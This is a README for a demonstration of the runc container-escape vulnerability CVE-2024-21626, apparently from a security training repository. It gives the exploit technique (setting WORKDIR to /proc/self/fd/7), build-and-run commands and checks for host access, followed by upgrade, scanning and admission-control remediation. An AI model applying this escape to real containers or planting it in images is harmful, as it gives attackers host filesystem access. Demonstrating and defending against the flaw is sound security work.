# Demo 27: Container Escape via runc (CVE-2024-21626)

## Overview

Demonstrates CVE-2024-21626, a critical container escape vulnerability in runc. By setting `WORKDIR` to `/proc/self/fd/7` (a file descriptor pointing to the host filesystem), a container can break out and access the host's filesystem.

## Attack Vector

The vulnerability exists in runc versions < 1.1.12. During container setup, runc leaks an internal file descriptor that references the host filesystem. By setting WORKDIR to `/proc/self/fd/7`, the container's working directory resolves to the host's filesystem root, allowing full read/write access.

## Prerequisites

- Docker with a **vulnerable** runc version (< 1.1.12)
- For safe testing, use minikube with an older VM image or a dedicated test VM

```bash
# Check your runc version first
runc --version
docker info | grep -i runc
```

## Running the Demo

```bash
# Check if your system is vulnerable
bash check-version.sh

# If vulnerable, build and test:
docker build -f Dockerfile.escape -t escape-test .
docker run --rm -it escape-test bash

# Inside the container:
ls -la /        # may show host filesystem
cat /etc/hostname   # if this shows the HOST hostname, escape succeeded
```

## What This Proves

- A two-line Dockerfile is sufficient to escape the container
- The escape gives full host filesystem access
- Any image pulled from a registry could contain this exploit
- Supply chain attacks could weaponize this silently

## Remediation

1. **Upgrade immediately**:
   - runc >= 1.1.12
   - containerd >= 1.7.13
   - Docker >= 25.0.2
2. **Scan images** for suspicious WORKDIR values pointing to `/proc/self/fd/`
3. **Use admission controllers** to reject images with unusual WORKDIR paths
4. **Monitor** for CVE advisories on container runtimes

## Cleanup

No persistent artifacts are created. Remove the test image with:

```bash
docker rmi escape-test
```
